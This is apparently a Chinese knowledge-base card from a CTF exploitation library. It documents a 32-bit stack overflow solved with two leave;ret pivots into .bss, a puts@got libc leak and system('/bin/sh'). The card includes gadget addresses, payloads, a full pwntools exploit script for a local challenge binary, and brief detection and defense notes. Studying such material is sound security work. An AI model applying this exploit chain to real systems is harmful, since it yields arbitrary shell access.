---
id: binary-pwn-stack-i386-two-stage-leave-ret-bss-pivot-puts-leak
title: 32 位 0x40 短 read 溢出且 main 只跑一次：两次 leave;ret 经 read@plt 把 ROP 写到 buf1/buf2，puts(puts@got) 泄 libc、pop ebx 栈平衡后 system("/bin/sh")
type: scenario
domain: binary
path: binary/pwn/stack
technique: i386-two-stage-leave-ret-bss-pivot-puts-got-leak
tags:
- pwn
- stack
- i386
- stack-pivot
- leave-ret
- bss
- ret2libc
- got-leak
- rop
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1361
  verified_at: '2026-12-17T13:40:26+08:00'
  notes: 已对照原文与图 17-29 核对：checksec i386/FULL RELRO/No canary/NX/No PIE 0x8048000；main count!=1337 exit、buf [ebp-0x28]、read 0x40；cyclic -l 0x6161616c→44；pop ebx;ret 0x0804836d、leave;ret 0x08048418；bss_start 0x0804A00C、buf1=+0x500、buf2=+0x400；三段 payload 与脚本逐行一致；运行输出 puts_addr:0xf7584ca0 后交互 ls 成功。未验证点：未本地跑 PoC。原文无受影响版本声明，未设 versions；标题/别名/技术名/正文无竞赛或题目名、无 flag 格式前缀与来源信息。
url: /docs/binary/pwn/stack/binary-pwn-stack-i386-two-stage-leave-ret-bss-pivot-puts-leak/
draft: false
kb_aliases:
- 两次 leave ret 栈迁移
- 两级栈迁移 bss
- 栈迁移 buf1 buf2
- pop ebx 栈平衡
- 32位 栈迁移 泄 puts
- leave ret 连续跳转
---

## 一句话结论

32 位程序 main 里 `read(0, buf, 0x40)` 只给 0x28 字节缓冲区（可溢出 0x18 字节、放不下完整 ROP），且 `count` 检查让 main 只能进一次；把 saved ebp 改为 bss 上的 buf1、返回地址改为 `read@plt`，让 `read(0, buf1, 0x100)` 把第二段链读进 bss，read 返回 `leave; ret` 后 ESP 迁到 buf1；在 buf1 上放 `puts(puts@plt)` 打印 `puts@got` 泄 libc（`pop ebx; ret` 吃掉 puts 的参数槽做栈平衡），再 `read(0, buf2, 0x100)` + `leave_ret` 二次迁移到 buf2，最后 buf2 里放 `0xdeadbeef + system + 0xdeadbeef + /bin/sh` 得 shell。

## 原理

- **保护（checksec）**：i386-32-little、FULL RELRO、No canary found、NX enabled、No PIE（0x8048000）。
- **main 的限制**：`if (count != 1337) exit(1); ++count; setvbuf(_bss_start, 0, 2, 0); puts("Try your best :"); return read(0, &buf, 0x40u);`，其中 `char buf; // [esp+0h] [ebp-28h]`。count 初值 1337、`++count` 后不再是 1337：main 只能进入一次（返回 main 会 exit(1)），不能靠 ret2main 重来。
- **溢出偏移**：gdb 爆破 `cyclic -l 0x6161616c` → 44，即 saved EIP 在偏移 44、saved EBP 在偏移 40（0x28）；64 字节读入中 40 字节缓冲 + 4 字节 EBP + 4 字节 EIP + 16 字节余量，放不下 `puts(puts@got)+system+/bin/sh` 整链，故迁 bss。
- **leave;ret 语义**：`leave` = `mov esp, ebp; pop ebp`、`ret` = `pop eip`；控制 saved ebp 与返回地址后，每次 `leave;ret` 都会 `pop` 出下一跳的 EBP、再 `ret` 到下一跳地址。
- **第一跳（main 的 leave;ret）**：payload = `'a'*40 + p32(buf1) + p32(read_plt) + p32(leave_ret) + p32(0) + p32(buf1) + p32(0x100)`。main 返回时 `pop ebp = buf1`、`ret` 到 read@plt；read 的返回地址是 leave_ret、参数 0/buf1/0x100 → `read(0, buf1, 0x100)` 把第二段读进 bss；read 返回后 `leave;ret`（ebp=buf1）→ esp=buf1，`pop ebp = [buf1]`、`ret = [buf1+4]`。
- **第二跳（buf1 上，0x100 字节）**：`p32(buf2) + p32(puts_plt) + p32(pop_ebx_ret) + p32(puts_got) + p32(read_plt) + p32(leave_ret) + p32(0) + p32(buf2) + p32(0x100)`。
  - `pop ebp` 取 buf2（下一跳目标），`ret` 到 puts@plt；此时 `[esp] = pop_ebx_ret`（puts 返回地址）、`[esp+4] = puts_got`（puts 参数）→ `puts(puts@got)` 泄 libc 地址；
  - puts 返回后 `pop ebx; ret` 把参数槽 puts_got 弹出（`pop ebx`）恢复 cdecl 栈平衡，再 ret 到 read@plt；
  - `read(0, buf2, 0x100)` 的返回地址是 leave_ret；read 完后 `leave;ret` 以 ebp=buf2 再迁到 buf2。
- **第三跳（buf2 上）**：`p32(0xdeadbeef) + p32(system_addr) + p32(0xdeadbeef) + p32(binsh_addr)`。leave：esp=buf2，`pop ebp=0xdeadbeef`，`ret=system_addr`；栈上随后是 system 的返回地址 0xdeadbeef 与参数 binsh_addr → `system("/bin/sh")`。
- **libc 计算**：`offset = puts_addr - puts_libc; system_addr = offset + system_libc; binsh_addr = offset + binsh_libc`。
- **bss 布局**：bss_start = 0x0804A00C；buf1 = bss_start + 0x500、buf2 = bss_start + 0x400，两次 0x100 的读入区间互不重叠（buf2 在低处、buf1 在高处，往 buf1 写 0x100 不会盖到 buf2）。

## 触发条件

- 32 位 ELF，No PIE（或 bss 地址已知）；栈溢出可覆盖 saved EBP 与返回地址，但可控字节不足以直接放完整 ROP 链。
- 程序有 `read@plt`（或有等价可把数据写到指定 bss 地址的函数），存在 `leave; ret` 与 `pop ebx; ret` 等 gadget。
- 程序导入了 puts 类函数且能拿到对应 libc（本题 `elf.libc`），可由 `puts(puts@got)` 泄 libc。
- 溢出能覆盖 saved EBP/返回地址（偏移需 gdb 校准）；main 只允许一次（可选的额外限制，正需要“一条链一次做完”）。

## 利用步骤

1. checksec：i386、FULL RELRO、无 canary、NX、No PIE。
2. IDA 看 main：`buf [ebp-0x28]`、`read 0x40`、`count` 判断；gdb `cyclic -l 0x6161616c` → 44（saved EBP=40、saved EIP=44）。
3. ROPgadget（`--only 'pop|ret'` / `--only 'leave|ret'`）找 `pop ebx; ret`=0x0804836d、`leave; ret`=0x08048418；取 puts_plt/puts_got/read_plt；bss_start=0x0804A00C，buf1=+0x500、buf2=+0x400。
4. 第一次 send（`recvuntil(" :\n")` 后）：`'a'*40 + p32(buf1) + p32(read_plt) + p32(leave_ret) + p32(0) + p32(buf1) + p32(0x100)`。
5. 第二次 send（buf1 内容）：`p32(buf2) + p32(puts_plt) + p32(pop_ebx_ret) + p32(puts_got) + p32(read_plt) + p32(leave_ret) + p32(0) + p32(buf2) + p32(0x100)`；`u32(recv(4))` 收 puts 地址。
6. 算 `system_addr`、`binsh_addr` 后第三次 send（buf2 内容）：`p32(0xdeadbeef) + p32(system_addr) + p32(0xdeadbeef) + p32(binsh_addr)`。
7. 进交互 shell（原文 `sh.interactive()` 后 `ls` 成功列出目录）。

## PoC

```python
#coding=utf8
from pwn import *
context.log_level = "debug"
sh = process('./chall')                # 二进制名用占位
elf = ELF('./chall')
libc = elf.libc
system_libc = libc.symbols['system']
binsh_libc = libc.search('/bin/sh').next()
puts_libc = libc.symbols['puts']
puts_plt = elf.symbols['puts']
puts_got = elf.got['puts']
read_plt = elf.symbols['read']
leave_ret = 0x08048418
pop_ebx_ret = 0x0804836d
bss_start = 0x0804A00C
buf1 = bss_start + 0x500
buf2 = bss_start + 0x400

payload  = 'a'*40
payload += p32(buf1) + p32(read_plt) + p32(leave_ret)
payload += p32(0x0) + p32(buf1) + p32(0x100)
sh.recvuntil(" :\n")
sh.send(payload)

payload  = p32(buf2) + p32(puts_plt) + p32(pop_ebx_ret) + p32(puts_got)
payload += p32(read_plt) + p32(leave_ret) + p32(0x0) + p32(buf2) + p32(0x100)
sh.sendline(payload)
puts_addr = u32(sh.recv(4))
print "puts_addr:" + hex(puts_addr)

offset = puts_addr - puts_libc
system_addr = offset + system_libc
binsh_addr = offset + binsh_libc

payload  = p32(0xdeadbeef) + p32(system_addr) + p32(0xdeadbeef) + p32(binsh_addr)
sh.sendline(payload)

sh.interactive()
```

说明：脚本、gadget 地址、bss 偏移均来自原文截图（python2 + pwntools 写法，`libc.search('/bin/sh').next()` 为 py2 语法）；原文运行输出 `puts_addr:0xf7584ca0`，随后 `$ ls` 成功。

## 变体与关联

- **通用模板**：`leave; ret` 把栈迁到 BSS 的原理与 `fake-4` 布局见 [[binary-pwn-stack-pivot-leave-ret-bss]]；本卡是「小溢出 → read@plt 写 buf1 → leave;ret 迁 buf1 → puts 泄 libc + read 写 buf2 → leave;ret 迁 buf2 → system」的两级接力实例。
- **64 位两轮 read 接力**：[[binary-pwn-stack-0x10-two-round-read-relay-bss-pivot]]（用函数内 `read(0, rbp-0x20, 0x30)` 做两轮；本卡是 32 位、直接借 PLT `read` 做两级）。
- **其它短溢出迁 BSS**：[[binary-pwn-stack-lea-rax-rbp-buf-short-read-bss-migration-orw]]、[[binary-pwn-stack-short-overflow-bss-pivot-3stage-srop-orw-syscall-wrapper]]、[[binary-pwn-stack-bss-pivot-write-gadget-chunked-orw]]。
- **变体**：第二次迁移可省掉 buf2 直接把 system 链放 buf1（只要 buf1 空间够）；`pop ebx; ret` 可用 `pop edi/esi/ebp; ret` 等任何只弹 1 个 dword 的 gadget 替代做栈平衡；也可用 `pop ebp; ret` 或 `xchg eax, esp` 等 pivot 代替。
- **边界**：No PIE 或已知 bss 是硬前提；若 buf1/buf2 区间重叠会破坏上一段；`read@plt` 的返回地址槽必须紧跟在参数之后（cdecl 顺序：返回地址、fd、buf、count）。

## 检测与防御

- 检测：崩溃/运行时 ESP 落在 `.bss` 区间；短时间两次 0x100 读入落点都在全局区并伴随 `leave; ret` 执行；`read@plt` 返回地址被覆盖为 `leave; ret`。
- 防御：`read` 长度严格等于缓冲区大小（0x40→0x28）；开启 Canary/PIE 让 EBP 覆盖与 bss/gadget 地址不可预测；用 `-fstack-protector` 与 `-fPIE -pie` 编译；Full RELRO 只保护 GOT，不能阻止本卡的 ROP。
- 审计：`read`/`fgets` 等读函数长度大于缓冲；`main` 一次后 `exit` 的设计并不等于安全，反而逼出单链利用；关注 `leave; ret` 结语与缺失的栈保护。
